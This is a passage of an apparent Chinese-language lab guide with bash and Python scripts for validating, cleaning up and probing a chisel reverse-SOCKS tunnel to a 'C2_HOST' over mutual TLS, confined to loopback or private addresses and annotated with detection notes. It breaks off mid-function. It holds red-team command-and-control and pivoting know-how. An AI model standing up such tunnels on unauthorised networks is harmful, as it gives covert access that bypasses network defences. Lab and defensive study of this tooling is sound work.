    openssl verify -CAfile "$VAL_CLIENT_CA" "$VAL_CLIENT_CERT" >/dev/null 2>&1 || die 3 E_VERIFY "client cert failed CA verify"
    emit_log "INFO" "cert.ok" 0 "lab CA, server and client certificates generated; private key modes 0600"
    printf 'E_OK: server_fingerprint=%s\nE_OK: server_fingerprint_plain=%s\n' "$fp_colon" "$fp_plain"
}
```
条件：见卡头前提；OpenSSL 3.5 LTS 可用；仅在隔离靶场生成测试证书，默认不覆盖已有材料（`--force` 才重签）；单 CA 靶场把同一 CA 复制为 `<CLIENT_CA>` 与 `<CA_PEM>`，需要双 CA 时分别替换两个路径并重签。
检测/噪声：纯本机文件生成，不发起网络连接、不触达公开证书透明日志；主机审计可见 `openssl` 进程与 `0600` 私钥创建；`cert.ok` 只记录事件，stdout 仅输出证书指纹（公开信息）与短码，不输出私钥内容。

### 9. `chisel-lab-setup.sh` 第 5/6 段：help 旗标、渲染产物、认证文件、证书与 systemd 单元校验

本段 `validate` 是静态校验核心：先核对 `/usr/local/bin/chisel` 存在且版本为 1.13.x，用 `chisel server --help` 与 `chisel client --help` 检查清单行涉及的旗标（`--port`、`--reverse`、`--socks5`、`--authfile`、`--tls-cert`、`--tls-key`、`--tls-ca`、`--keepalive`、`--fingerprint`、`--auth`），再检查 `./out` 四份产物、`users.json` 的 `restrict` 解码值与 JSON 转义、`client.env` 与 authfile 一致性、`--auth` 未出现在客户端单元、关键 systemd 指令齐全、证书链/私钥匹配/SAN/指纹，最后调用 `systemd-analyze verify` 校验渲染后的两个单元。

```bash
# chisel-lab-setup.sh 第 5/6 段：help 旗标、产物、认证文件、证书与 systemd 单元校验
# norm_fp：把指纹串归一化为去 sha256: 前缀、去冒号的小写十六进制；输入任意展示形式，输出去分隔串。
norm_fp() {
    printf '%s' "$1" | sed -e 's/^sha256://' -e 's/://g' | tr 'A-F' 'a-f'
}

# need_flag：核对 chisel 子命令 --help 文本是否包含指定旗标；缺旗标按 E_VERIFY(3) 退出。
need_flag() {
    local flag="$1" help_text="$2"
    grep -Fq -- "$flag" <<<"$help_text" || die 3 E_VERIFY "chisel help missing flag: $flag"
}

# cmd_validate：校验 chisel 1.13.x 旗标、渲染产物、权限、authfile/client.env、证书与 systemd 单元。
# 输入 skip_systemd（1 跳过 systemd-analyze verify）；失败按 D02 退出 1/2/3/4，成功写 JSONL 与 stdout。
cmd_validate() {
    local skip_systemd="$1" chisel_bin="${CHISEL_BIN:-/usr/local/bin/chisel}"
    local ver srv_help cli_help f mode rendered_fp fp_colon
    # 1) 核对原版二进制、1.13.x 版本与 server/client 帮助旗标；旗标缺失说明版本/构建不匹配。
    [ -x "$chisel_bin" ] || die 2 E_INTERNAL "chisel binary not found: $chisel_bin"
    ver="$("$chisel_bin" --version 2>&1 || true)"
    grep -q '1\.13\.' <<<"$ver" || die 3 E_VERSION "chisel 1.13.x required"
    srv_help="$("$chisel_bin" server --help 2>&1 || true)"
    cli_help="$("$chisel_bin" client --help 2>&1 || true)"
    for f in --port --reverse --socks5 --authfile --tls-cert --tls-key --tls-ca --keepalive; do
        need_flag "$f" "$srv_help"
    done
    for f in --tls-ca --tls-cert --tls-key --fingerprint --auth; do
        need_flag "$f" "$cli_help"
    done
    emit_log "INFO" "flag.ok" 0 "chisel 1.13.x server/client help flags verified"
    # 2) 检查四份渲染产物存在与权限：users.json、client.env、服务端/客户端私钥必须 0600。
    for f in "$OUT_DIR/users.json" "$OUT_DIR/chisel-server.service" "$OUT_DIR/client.env" "$OUT_DIR/chisel-client.service"; do
        [ -f "$f" ] || die 1 E_ARG "rendered file missing: $f (run render first)"
    done
    for f in "$OUT_DIR/users.json" "$OUT_DIR/client.env" "$VAL_SERVER_KEY" "$VAL_CLIENT_KEY"; do
        [ -f "$f" ] || die 1 E_ARG "required file missing: $f"
        mode="$(stat -c '%a' "$f")" || die 4 E_PERM "cannot stat $f"
        [ "$mode" = "600" ] || die 4 E_PERM "file mode must be 0600: $f (got $mode)"
    done
    # 3) 校验 authfile 与 client.env：只允许一个测试用户，restrict 解码后精确锚定，
    #    密码比较在 Python 内完成，失败信息不打印密码或 AUTH 全文。
    python3 - "$OUT_DIR/users.json" "$OUT_DIR/client.env" <<'PY' || exit $?
import json, os, sys
users_path, env_path = sys.argv[1], sys.argv[2]
user = os.environ["VAL_CHISEL_USER"]
password = os.environ["VAL_CHISEL_PASS"]
socks = os.environ["VAL_SOCKS_PORT"]
try:
    with open(users_path, "r", encoding="utf-8") as fh:
        data = json.load(fh)
except (OSError, ValueError, UnicodeDecodeError):
    print("E_JSON: users.json is not valid JSON", file=sys.stderr); sys.exit(3)
# 顶层必须恰好一个键且等于测试用户名，避免混入额外账号或通配用户。
if not isinstance(data, dict) or list(data.keys()) != [user]:
    print("E_VERIFY: users.json must contain exactly the lab test user", file=sys.stderr); sys.exit(3)
entry = data[user]
if not isinstance(entry, dict) or entry.get("pass") != password:
    print("E_VERIFY: users.json pass mismatch", file=sys.stderr); sys.exit(3)
# JSON 解码后的正则应含字面点转义 \. 并完整锚定 ^...$；源文件必须写 \\.
expected_acl = "^R:127\\.0\\.0\\.1:" + socks + "$"
if entry.get("restrict") != expected_acl:
    print("E_VERIFY: users.json restrict mismatch (need \\. escapes and exact anchors)", file=sys.stderr); sys.exit(3)
# client.env 仅允许空行、# 注释与一行 AUTH=<user>:<pass>，且与 users.json 的测试口令一致。
lines = []
try:
    with open(env_path, "r", encoding="utf-8") as fh:
        for raw in fh:
            line = raw.rstrip("\n")
            if line and not line.startswith("#"):
                lines.append(line)
except OSError:
    print("E_PERM: client.env read failed", file=sys.stderr); sys.exit(4)
if lines != ["AUTH=" + user + ":" + password]:
    print("E_VERIFY: client.env must contain only AUTH=<CHISEL_USER>:<CHISEL_PASS>", file=sys.stderr); sys.exit(3)
PY
    emit_log "INFO" "authfile.ok" 0 "users.json ACL anchored and client.env AUTH matches"
    # 4) 检查渲染文本：无残留占位符、EnvironmentFile 存在、ExecStart 不含 --auth、关键指令齐全。
    if grep -RqE '<[A-Z][A-Z0-9_]*>' "$OUT_DIR/users.json" "$OUT_DIR/client.env" \
        "$OUT_DIR/chisel-server.service" "$OUT_DIR/chisel-client.service"; then
        die 1 E_ARG "unreplaced placeholder remains in rendered files"
    fi
    grep -Eq '^EnvironmentFile=/etc/chisel/client\.env$' "$OUT_DIR/chisel-client.service" \
        || die 3 E_VERIFY "client unit missing EnvironmentFile=/etc/chisel/client.env"
    # 正则只匹配独立 --auth 旗标，避免把服务端的 --authfile 误判为明文认证参数。
    if grep -Eq '(^|[[:space:]])--auth([=[:space:]]|$)' "$OUT_DIR/chisel-client.service"; then
        die 3 E_VERIFY "--auth must not appear in client unit (use EnvironmentFile)"
    fi
    for f in "$OUT_DIR/chisel-server.service" "$OUT_DIR/chisel-client.service"; do
        grep -Fq 'Restart=on-failure' "$f" || die 3 E_VERIFY "unit missing Restart=on-failure: $f"
        grep -Fq 'NoNewPrivileges=true' "$f" || die 3 E_VERIFY "unit missing NoNewPrivileges=true: $f"
    done
    grep -Fq -- "--authfile /etc/chisel/users.json" "$OUT_DIR/chisel-server.service" \
        || die 3 E_VERIFY "server unit missing --authfile /etc/chisel/users.json"
    grep -Fq -- "https://$VAL_C2_HOST:$VAL_CHISEL_PORT" "$OUT_DIR/chisel-client.service" \
        || die 3 E_VERIFY "client unit missing https://<C2_HOST>:<CHISEL_PORT>"
    grep -Fq -- "R:$VAL_SOCKS_PORT:socks" "$OUT_DIR/chisel-client.service" \
        || die 3 E_VERIFY "client unit missing R:<SOCKS_PORT>:socks"
    emit_log "INFO" "unit.text" 0 "rendered unit text and required flags verified"
    # 5) 证书校验：CA 链、证书与私钥公钥一致、SAN 覆盖 <C2_HOST>、渲染指纹与证书一致。
    for f in "$VAL_CA_PEM" "$VAL_SERVER_CERT" "$VAL_SERVER_KEY" "$VAL_CLIENT_CA" "$VAL_CLIENT_CERT" "$VAL_CLIENT_KEY"; do
        [ -f "$f" ] || die 1 E_ARG "certificate material missing: $f (run cert first)"
    done
    command -v openssl >/dev/null 2>&1 || die 2 E_INTERNAL "openssl is required"
    openssl verify -CAfile "$VAL_CA_PEM" "$VAL_SERVER_CERT" >/dev/null 2>&1 || die 3 E_VERIFY "server cert chain invalid"
    openssl verify -CAfile "$VAL_CLIENT_CA" "$VAL_CLIENT_CERT" >/dev/null 2>&1 || die 3 E_VERIFY "client cert chain invalid"
    diff <(openssl x509 -in "$VAL_SERVER_CERT" -noout -pubkey 2>/dev/null) \
         <(openssl pkey -in "$VAL_SERVER_KEY" -pubout 2>/dev/null) >/dev/null \
        || die 3 E_VERIFY "server key does not match server cert"
    diff <(openssl x509 -in "$VAL_CLIENT_CERT" -noout -pubkey 2>/dev/null) \
         <(openssl pkey -in "$VAL_CLIENT_KEY" -pubout 2>/dev/null) >/dev/null \
        || die 3 E_VERIFY "client key does not match client cert"
    openssl x509 -in "$VAL_SERVER_CERT" -noout -ext subjectAltName 2>/dev/null | grep -Fq "$VAL_C2_HOST" \
        || die 3 E_VERIFY "server cert SAN does not cover <C2_HOST>"
    # 从渲染后的客户端单元取 --fingerprint 实际值，与当前服务端证书指纹归一化后比较。
    rendered_fp="$(grep -oE -- '--fingerprint [^ ]+' "$OUT_DIR/chisel-client.service" | awk '{print $2}' | head -n1)"
    [ -n "$rendered_fp" ] || die 3 E_VERIFY "client unit missing --fingerprint value"
    fp_colon="$(openssl x509 -in "$VAL_SERVER_CERT" -noout -fingerprint -sha256 2>/dev/null | sed 's/^.*=//')" \
        || die 3 E_VERIFY "cannot read server fingerprint"
    [ "$(norm_fp "$rendered_fp")" = "$(norm_fp "$fp_colon")" ] \
        || die 3 E_VERIFY "rendered SERVER_FINGERPRINT does not match server cert"
    emit_log "INFO" "cert.check" 0 "certificate chains, key pairs, SAN and fingerprint verified"
    # 6) 系统用户与 systemd 单元：systemd-analyze verify 校验渲染后的两个单元；--skip-systemd-verify 仅跳过本步。
    id -u chisel >/dev/null 2>&1 || die 1 E_ARG "system user chisel missing; create a nologin system user first"
    if [ "$skip_systemd" = "1" ]; then
        emit_log "WARN" "unit.verify" 0 "systemd-analyze verify skipped by option"
    else
        command -v systemd-analyze >/dev/null 2>&1 || die 2 E_INTERNAL "systemd-analyze not found"
        if ! systemd-analyze verify "$OUT_DIR/chisel-server.service" "$OUT_DIR/chisel-client.service" >/dev/null 2>&1; then
            # 诊断输出可能含路径但不含秘密；要求人工查看完整输出后修正单元。
            systemd-analyze verify "$OUT_DIR/chisel-server.service" "$OUT_DIR/chisel-client.service" >&2 || true
            die 3 E_VERIFY "systemd-analyze verify failed for rendered units"
        fi
        emit_log "INFO" "unit.verify" 0 "systemd-analyze verify passed for server and client units"
    fi
    emit_log "INFO" "validate.ok" 0 "chisel lab config validation passed"
    printf 'E_OK: flags, authfile, client.env, certificates, permissions and units validated\n'
}
```
条件：见卡头前提；需已安装 chisel 1.13.x 到 `/usr/local/bin/chisel`（或经 `CHISEL_BIN` 指定）、已创建系统用户 `chisel`、已运行 `cert` 与 `render`；完整 `systemd-analyze verify` 前需把 `/etc/chisel/users.json` 与 `/etc/chisel/client.env` 安装到单元引用路径，未安装时用 `--skip-systemd-verify` 先做文本校验，安装后再重跑完整校验。
检测/噪声：校验过程只读文件、执行 `chisel --help`/`--version`、`openssl verify`/`pkey`、`stat` 与 `systemd-analyze verify`，不启动服务、不监听端口；`flag.ok`/`authfile.ok`/`unit.text`/`cert.check`/`unit.verify`/`validate.ok` 写入 stderr JSONL；失败 `fatal` 不含口令与私钥。

### 10. `chisel-lab-setup.sh` 第 6/6 段：staging 清理与子命令分发

本段提供 `cleanup`，删除本卡 `render`/`cert` 明确生成的 staging 文件与证书（含 CA 私钥与 `.srl`），拒绝空路径与根目录；不触碰已安装到 `/etc/systemd/system`、`/etc/chisel` 的单元与配置，后者由正文「清理与回滚」用 `systemctl` 与受控删除步骤处理。末尾 `main` 按子命令分发，`--help` 不读配置，`cleanup` 跳过字段校验以便清理未完成配置。

```bash
# chisel-lab-setup.sh 第 6/6 段：staging 清理与子命令分发

# cmd_cleanup：删除本卡 staging 产物与生成的测试证书/私钥；不停止已安装的 systemd 服务。
# 输入 VAL_* 路径；输出删除摘要；删除被拒退出 4（E_PERM），拒绝空值/根目录退出 1（E_ARG）。
cmd_cleanup() {
    local target
    # 只删除本卡固定产物路径；拒绝空值与根目录，避免误删系统文件或用户目录。
    for target in "$OUT_DIR/users.json" "$OUT_DIR/chisel-server.service" \
                  "$OUT_DIR/client.env" "$OUT_DIR/chisel-client.service" \
                  "$VAL_SERVER_CERT" "$VAL_SERVER_KEY" "$VAL_CLIENT_CA" \
                  "$VAL_CLIENT_CERT" "$VAL_CLIENT_KEY" "$VAL_CA_PEM" \
                  "$(dirname "$VAL_CA_PEM")/ca.key" "$(dirname "$VAL_CA_PEM")/ca.srl"; do
        [ -n "$target" ] && [ "$target" != "/" ] || die 1 E_ARG "unsafe cleanup path"
        if [ -e "$target" ]; then
            rm -f -- "$target" || die 4 E_PERM "cannot remove: $target"
        fi
    done
    # 仅当 out 目录为空时移除，不递归删除未知文件；证书目录保留，以免误删同目录其他材料。
    rmdir "$OUT_DIR" 2>/dev/null || true
    emit_log "INFO" "cleanup.ok" 0 "staging files and certificates removed; installed system units untouched"
    printf 'E_OK: removed staging files and lab certs; stop/remove installed system units manually if present\n'
}

# main：子命令分发；先解析子命令，help 不读配置；其余先 load_config，再按需校验字段并调用职责函数。
# 输入命令行参数；输出由子命令决定；未知子命令退出 1（E_ARG）。
main() {
    local sub="${1:-help}"
    [ "$#" -gt 0 ] && shift || true
    case "$sub" in
        help|--help|-h) print_help; return 0 ;;
        render|cert|validate|cleanup) : ;;
        *) die 1 E_ARG "unknown subcommand: $sub" ;;
    esac
    load_config "$@"
    # cleanup 允许在部分产物已删除后再次运行，因此跳过字段校验。
    [ "$sub" = "cleanup" ] || validate_config
    local force=0 skip_systemd=0
    for arg in "$@"; do
        case "$arg" in
            --force) force=1 ;;
            --skip-systemd-verify) skip_systemd=1 ;;
        esac
    done
    case "$sub" in
        render)   cmd_render ;;
        cert)     cmd_cert "$force" ;;
        validate) cmd_validate "$skip_systemd" ;;
        cleanup)  cmd_cleanup ;;
    esac
}

# 仅直接执行本脚本时进入 main；被其他靶场脚本 source 时只导出函数，不触发子命令。
if [[ "${BASH_SOURCE[0]}" == "$0" ]]; then
    main "$@"
fi
```
条件：见卡头前提；`cleanup` 不要求口令已导出，只依赖 `VAL_*` 路径默认值或配置；只删除本卡 staging 与证书文件，不执行 `systemctl stop/disable`、不删 `/etc` 已安装文件，避免误停其他服务。
检测/噪声：清理仅在本地删除文件，不产生网络行为；文件删除在主机审计中表现为目标路径的 `unlink`；`cleanup.ok` 记录事件与提示，不含口令、私钥或已删除文件内容。

### 11. `chisel-lab-probe.sh` 第 1/3 段：文件头、默认值、JSONL 日志与配置读取

本段是动态探针的公共基础：声明用途与边界，给出连接参数默认值与 `LAB_HTTP_PORT`（临时本机 HTTP 目标端口，默认 `8080`，仅绑定 `127.0.0.1`，不属于卡头 12 个占位符，也不是 chisel 配置项），提供与 `chisel-lab-setup.sh` 同字段口径的 `emit_log`/`die` 与 `print_help`，并实现只读取连接参数的 `load_probe_config`。探针**不读取、不打印 `<CHISEL_PASS>`**；负向认证测试只用子进程环境变量里的错误 `AUTH`，真实口令仍只由已安装的 `/etc/chisel/client.env` 提供给 systemd 客户端。

```bash
#!/usr/bin/env bash
# chisel-lab-probe.sh 第 1/3 段：文件头、默认值、JSONL 日志与配置读取
# 用途：在已授权隔离靶场对运行中的 chisel 服务做回环动态探针：核对 systemd 状态与监听、
#       以错误 AUTH 与无客户端证书做负向拒绝、经 127.0.0.1:<SOCKS_PORT> 访问临时本机 HTTP 目标。
# 输入：--config <path>、--lab-http-port <port>、CSKF_* 环境变量、chisel-lab.json 与默认值。
# 输出：stdout 摘要与 stderr D02 JSON Lines；退出码 0-4 按 D02 第 5.1 节。
set -euo pipefail
LC_ALL=C

# 探针只读取连接与证书字段；口令不参与探测，始终不被读取、导出或打印。
DEFAULT_CONFIG="./chisel-lab.json"
DEFAULT_C2_HOST="127.0.0.1"
DEFAULT_CHISEL_PORT="8443"
DEFAULT_SOCKS_PORT="1080"
DEFAULT_CHISEL_USER="chisel_lab"
DEFAULT_SERVER_CERT="/etc/chisel/certs/server.crt"
DEFAULT_CLIENT_CERT="/etc/chisel/certs/client.crt"
DEFAULT_CLIENT_KEY="/etc/chisel/certs/client.key"
DEFAULT_CA_PEM="/etc/chisel/certs/ca.crt"
DEFAULT_SERVER_FINGERPRINT=""
DEFAULT_LAB_HTTP_PORT="8080"
# 探针用原版 chisel 二进制发起短时负向/正向连接；路径可经 CHISEL_BIN 覆盖。
CHISEL_BIN="${CHISEL_BIN:-/usr/local/bin/chisel}"

# 日志与配置解析依赖 Python 3；缺失时只能输出纯文本并按 E_INTERNAL(2) 退出。
command -v python3 >/dev/null 2>&1 || { printf 'E_INTERNAL: python3 is required\n' >&2; exit 2; }

# emit_log：向 stderr 写一行 D02 第 4 节 JSON Lines，字段口径与 chisel-lab-setup.sh 一致。
# 输入 level/event/rc/msg 与可选 err；不打印口令、AUTH 原文或私钥。
emit_log() {
    local level="$1" event="$2" rc="$3" msg="$4" err="${5:-}"
    python3 - "$level" "$event" "$rc" "$msg" "$err" >&2 <<'PY'
import json, sys
from datetime import datetime, timezone
level, event, rc, msg, err = sys.argv[1], sys.argv[2], int(sys.argv[3]), sys.argv[4], sys.argv[5]
# 时间戳统一取 UTC 毫秒并保留 Z，避免本地时区与秒级精度偏离 D02 第 4.1 节。
now = datetime.now(timezone.utc)
stamp = now.strftime("%Y-%m-%dT%H:%M:%S.") + "%03dZ" % (now.microsecond // 1000)
record = {
    "ts": stamp, "level": level, "component": "chisel_lab", "event": event,
    "session_id": "", "task_id": "", "rc": rc,
    "msg": msg.replace("\n", " ").replace("\r", " ")[:256],
}
# err 仅在非空时出现，同样压成单行并限长。
if err:
    record["err"] = err.replace("\n", " ").replace("\r", " ")[:256]
sys.stderr.write(json.dumps(record, ensure_ascii=False) + "\n")
PY
}

# die：写一条 ERROR/fatal JSONL 并以携带的 D02 退出码退出；不输出秘密。
die() {
    local code="$1" short="$2" msg="$3"
    emit_log "ERROR" "fatal" "$code" "$msg" "$short: $msg"
    exit "$code"
}

# print_help：输出探针选项与依赖；不读配置、不写文件、不访问网络。
print_help() {
    cat <<'EOF'
Usage: chisel-lab-probe.sh [--config <path>] [--lab-http-port <port>] [--help]
  需已运行 chisel-server 与 chisel-client；探针仅在 127.0.0.1 临时启动本机 HTTP 目标，
  依次核对服务与监听、3 次错误 AUTH 拒绝、缺客户端证书拒绝与经 SOCKS 的回环 200。
  优先级：CSKF_* 环境变量 > chisel-lab.json > 脚本默认值；不读取、不输出任何口令。
EOF
}

# load_probe_config：合并环境变量、JSON 与默认值并导出 VAL_*；仅供探针读取连接参数。
# 输入配置文件路径与显式标记（1 表示 --config 指定）；显式缺失退 1，JSON 非法退 3，读拒绝退 4。
load_probe_config() {
    local cfg_file="$1" explicit="$2" tmp
    tmp="$(mktemp)" || die 4 E_PERM "cannot create temp file"
    # 环境变量优先于 JSON；JSON 拒绝 BOM、重复键与非对象；错误文本不得带出口令。
    python3 - "$cfg_file" "$explicit" >"$tmp" <<'PY' || { rc=$?; rm -f "$tmp"; exit "$rc"; }
import json, os, sys
cfg_path, explicit = sys.argv[1], sys.argv[2] == "1"
defaults = {
    "c2_host": "127.0.0.1", "chisel_port": "8443", "socks_port": "1080",
    "chisel_user": "chisel_lab", "server_cert": "/etc/chisel/certs/server.crt",
    "client_cert": "/etc/chisel/certs/client.crt",
    "client_key": "/etc/chisel/certs/client.key",
    "ca_pem": "/etc/chisel/certs/ca.crt", "server_fingerprint": "",
}
fields = dict(defaults)
env_set = set()
# 第一层：非空 CSKF_* 覆盖默认值并标记来源，后续 JSON 层不得覆盖。
for key in defaults:
    env_value = os.environ.get("CSKF_" + key.upper())
    if env_value is not None and env_value != "":
        fields[key] = env_value
        env_set.add(key)
# 第二层：读取 JSON；显式指定但不存在按 E_ARG(1)，默认路径不存在跳过。
if os.path.exists(cfg_path):
    try:
        with open(cfg_path, "r", encoding="utf-8") as fh:
            raw = fh.read()
    except PermissionError:
        print("E_PERM: config file read denied", file=sys.stderr); sys.exit(4)
    except OSError:
        print("E_NET: config file read failed", file=sys.stderr); sys.exit(2)
    if raw.startswith("\ufeff"):
        print("E_JSON: UTF-8 BOM not allowed", file=sys.stderr); sys.exit(3)
    try:
        # object_pairs_hook 拒绝重复键，避免同名字段被后者静默覆盖。
        def no_dups(pairs):
            out = {}
            for k, v in pairs:
                if k in out:
                    raise ValueError("duplicate key")
                out[k] = v
            return out
        data = json.loads(raw, object_pairs_hook=no_dups)
    except (ValueError, UnicodeDecodeError):
        print("E_JSON: invalid JSON config", file=sys.stderr); sys.exit(3)
    if not isinstance(data, dict):
        print("E_JSON: top-level must be an object", file=sys.stderr); sys.exit(3)
    for key in defaults:
        if key in env_set or key not in data:
            continue
        if key in ("chisel_port", "socks_port"):
            val = data[key]
            if isinstance(val, bool) or not isinstance(val, (int, str)):
                print("E_VERIFY: port field must be integer or string", file=sys.stderr); sys.exit(3)
            fields[key] = str(val)
        elif isinstance(val, str):
            fields[key] = val
        else:
            print("E_VERIFY: field must be string: " + key, file=sys.stderr); sys.exit(3)
elif explicit:
    print("E_ARG: explicit --config does not exist", file=sys.stderr); sys.exit(1)
# 拒绝换行，避免导出到 shell 变量时破坏行协议。
for value in fields.values():
    if "\n" in value or "\r" in value:
        print("E_ARG: field contains newline", file=sys.stderr); sys.exit(1)
sys.stdout.write("\n".join("VAL_%s=%s" % (k.upper(), v) for k, v in fields.items()) + "\n")
PY
    # 逐行导出 VAL_*；值只按首个 '=' 切分，探针不读取 chisel_pass。
    while IFS= read -r line; do
        [ -n "$line" ] || continue
        export "${line%%=*}=${line#*=}"
    done < "$tmp"
    rm -f "$tmp"
}
```
条件：见卡头前提；`chisel-server` 与 `chisel-client` 两个 systemd 单元已启动，`chisel` 1.13.x 在 `/usr/local/bin/chisel`（或 `CHISEL_BIN`），`timeout`/`ss`/`systemctl`/`curl`/`openssl`/`journalctl` 在 `PATH` 中；探针运行用户需能读取客户端证书与私钥、CA 与服务端证书（通常为 root 或 `chisel` 用户）；临时 HTTP 端口 `<LAB_HTTP_PORT>` 未被占用且与 `<CHISEL_PORT>`、`<SOCKS_PORT>` 不同。
检测/噪声：读取本地配置与证书、写一个 0600 临时文件后删除，不访问外部地址；负向测试用原版 `chisel client` 在子进程环境里带**错误** `AUTH`（不是真实口令，短时存在且不进 argv），无客户端证书测试只带 `--tls-ca` 与 `--fingerprint`；所有输出只写事件与状态，不回显 `AUTH` 或私钥。

### 12. `chisel-lab-probe.sh` 第 2/3 段：字段校验、指纹解析、服务与监听核对、负向拒绝

本段实现探针前半主流程：校验端口/回环地址/证书可读性与依赖，确定服务端指纹（显式值优先，空则从 `<SERVER_CERT>` 计算），确认两个单元 active 与 `<CHISEL_PORT>` 监听、`127.0.0.1:<SOCKS_PORT>` 反向 SOCKS 监听归属；随后连续 3 次以错误 `AUTH`（经子进程环境变量传入，**不写进命令行**，且只使用错误口令）发起短时连接并期望被拒（`auth.reject`），再以不带客户端证书的连接期望在 TLS 层被拒（`mtls.reject`）；最后在 `journalctl -u chisel-server` 最近日志中查找拒绝关键词（`journal.reject_log`，措辞随版本变化，只作提示）。动态探针的负向预期与 `chisel` 1.13.x 日志措辞属版本相关，标注为需在隔离靶场复核的观测。

```bash
# chisel-lab-probe.sh 第 2/3 段：字段校验、指纹解析、服务与监听核对、负向拒绝

# norm_fp：去掉可选 sha256: 前缀、冒号与空白并转小写，仅用于指纹格式核对。
norm_fp() {
    local fp="${1#sha256:}"
    printf '%s' "$fp" | tr -d ':[:space:]' | tr '[:upper:]' '[:lower:]'
}

# validate_probe_config：校验探测所需字段与本机依赖；失败退 1（E_ARG）或 3（E_VERIFY）。
validate_probe_config() {
    # 地址仍限定回环或隔离私网 IPv4，避免探针把连接引向公网。
    [[ "$VAL_C2_HOST" =~ ^(127\.0\.0\.1|10\.[0-9.]+|192\.168\.[0-9.]+|172\.(1[6-9]|2[0-9]|3[01])\.[0-9.]+)$ ]] \
        || die 1 E_ARG "C2_HOST must be loopback or private IPv4"
    local p
    # 三个端口必须是 1-65535 数字且互不冲突；HTTP 目标端口要求 ≥1024。
    for p in "$VAL_CHISEL_PORT" "$VAL_SOCKS_PORT" "$LAB_HTTP_PORT"; do
        [[ "$p" =~ ^[0-9]{1,5}$ ]] && [ "$p" -ge 1 ] && [ "$p" -le 65535 ] \
            || die 1 E_ARG "port out of range: $p"
    done
    [ "$VAL_CHISEL_PORT" != "$VAL_SOCKS_PORT" ] || die 1 E_ARG "CHISEL_PORT and SOCKS_PORT must differ"
    [ "$LAB_HTTP_PORT" -ge 1024 ] || die 1 E_ARG "LAB_HTTP_PORT below 1024"
    [ "$LAB_HTTP_PORT" != "$VAL_CHISEL_PORT" ] && [ "$LAB_HTTP_PORT" != "$VAL_SOCKS_PORT" ] \
        || die 1 E_ARG "LAB_HTTP_PORT conflicts with chisel ports"
    [[ "$VAL_CHISEL_USER" =~ ^[A-Za-z0-9._-]{1,64}$ ]] || die 1 E_ARG "invalid CHISEL_USER"
    # 探针需要读取 CA、客户端证书/私钥与服务端证书（用于计算或核对指纹）。
    local f
    for f in "$VAL_CA_PEM" "$VAL_CLIENT_CERT" "$VAL_CLIENT_KEY" "$VAL_SERVER_CERT"; do
        [ -r "$f" ] || die 3 E_VERIFY "required file not readable: $f"
    done
    [ -x "$CHISEL_BIN" ] || die 2 E_INTERNAL "chisel binary not executable: $CHISEL_BIN"
    for f in timeout ss systemctl curl openssl journalctl; do
        command -v "$f" >/dev/null 2>&1 || die 2 E_INTERNAL "missing command: $f"
    done
}

# resolve_fingerprint：优先使用显式 SERVER_FINGERPRINT，否则从服务端叶证书计算 SHA-256。
# 输出原始指纹供 --fingerprint；无法得到时退 3（E_VERIFY）。
resolve_fingerprint() {
    local fp="$VAL_SERVER_FINGERPRINT"
    if [ -z "$fp" ]; then
        fp="$(openssl x509 -in "$VAL_SERVER_CERT" -noout -fingerprint -sha256 2>/dev/null | sed 's/^.*=//')" \
            || die 3 E_VERIFY "cannot compute server fingerprint"
    fi
    [ -n "$(norm_fp "$fp")" ] || die 3 E_VERIFY "empty server fingerprint"
    printf '%s' "$fp"
}

# check_services：确认两个 systemd 单元 active 且服务端 <CHISEL_PORT> 在监听；否则退 2。
check_services() {
    systemctl is-active --quiet chisel-server || die 2 E_INTERNAL "chisel-server is not active"
    systemctl is-active --quiet chisel-client || die 2 E_INTERNAL "chisel-client is not active"
    # ss 按本地端口过滤；服务端默认监听所有地址，输出中出现 :<CHISEL_PORT> 即视为在监听。
    local out
    out="$(ss -lntH "sport = :$VAL_CHISEL_PORT" 2>/dev/null || true)"
    printf '%s\n' "$out" | grep -Fq ":$VAL_CHISEL_PORT" \
        || die 2 E_NET "server port $VAL_CHISEL_PORT not listening"
    emit_log "INFO" "service.ok" 0 "chisel-server and chisel-client active; server port listening"
}

# check_socks_listener：核对服务端已在 127.0.0.1:<SOCKS_PORT> 建立反向 SOCKS 监听。
# 非 root 时 ss 可能不显示进程名，仍按地址判定并给出提示；root 时额外确认进程名为 chisel。
check_socks_listener() {
    local out
    out="$(ss -lntH "sport = :$VAL_SOCKS_PORT" 2>/dev/null || true)"
    printf '%s\n' "$out" | grep -Fq "127.0.0.1:$VAL_SOCKS_PORT" \
        || die 2 E_NET "reverse SOCKS listener 127.0.0.1:$VAL_SOCKS_PORT not found"
    if [ "$(id -u)" -eq 0 ]; then
        printf '%s\n' "$out" | grep -Fq '"chisel"' \
            || die 3 E_VERIFY "SOCKS listener exists but is not owned by chisel"
        emit_log "INFO" "socks.listen" 0 "reverse SOCKS listener present on loopback and owned by chisel"
    else
        emit_log "WARN" "socks.listen" 0 "reverse SOCKS listener present; run as root to confirm process owner"
    fi
}

# probe_auth_reject：用错误 AUTH（经环境变量，不进命令行）连续尝试 3 次，期望服务端拒绝。
# 返回 0 说明认证未生效退 3（E_VERIFY），超时退 2（E_TIMEOUT）；正常拒绝记 auth.reject（rc=4）。
probe_auth_reject() {
    local fp="$1" i rc
    for i in 1 2 3; do
        # 每次使用不同错误口令；仅存在于短时子进程环境，不是真实测试口令。
        if timeout 8 env AUTH="$VAL_CHISEL_USER:wrong-lab-pass-$i-not-secret" "$CHISEL_BIN" client \
            --tls-ca "$VAL_CA_PEM" --tls-cert "$VAL_CLIENT_CERT" --tls-key "$VAL_CLIENT_KEY" \
            --fingerprint "$fp" "https://$VAL_C2_HOST:$VAL_CHISEL_PORT" >/dev/null 2>&1; then
            die 3 E_VERIFY "wrong AUTH attempt $i was unexpectedly accepted"
        else
            rc=$?
        fi
        # 超时可能是服务端未响应或客户端在重试，不视作明确拒绝。
        [ "$rc" -ne 124 ] || die 2 E_TIMEOUT "wrong AUTH attempt $i timed out"
        emit_log "WARN" "auth.reject" 4 "wrong AUTH attempt $i rejected as expected"
    done
}

# probe_mtls_reject：不带客户端证书与私钥连接，期望 TLS 层因缺少客户端证书失败。
# 返回 0 说明服务端未要求客户端证书退 3（E_VERIFY），超时退 2（E_TIMEOUT）。
probe_mtls_reject() {
    local fp="$1" rc
    if timeout 8 "$CHISEL_BIN" client --tls-ca "$VAL_CA_PEM" --fingerprint "$fp" \
        "https://$VAL_C2_HOST:$VAL_CHISEL_PORT" >/dev/null 2>&1; then
        die 3 E_VERIFY "connection without client certificate was unexpectedly accepted"
    else
        rc=$?
    fi
    [ "$rc" -ne 124 ] || die 2 E_TIMEOUT "mTLS negative test timed out"
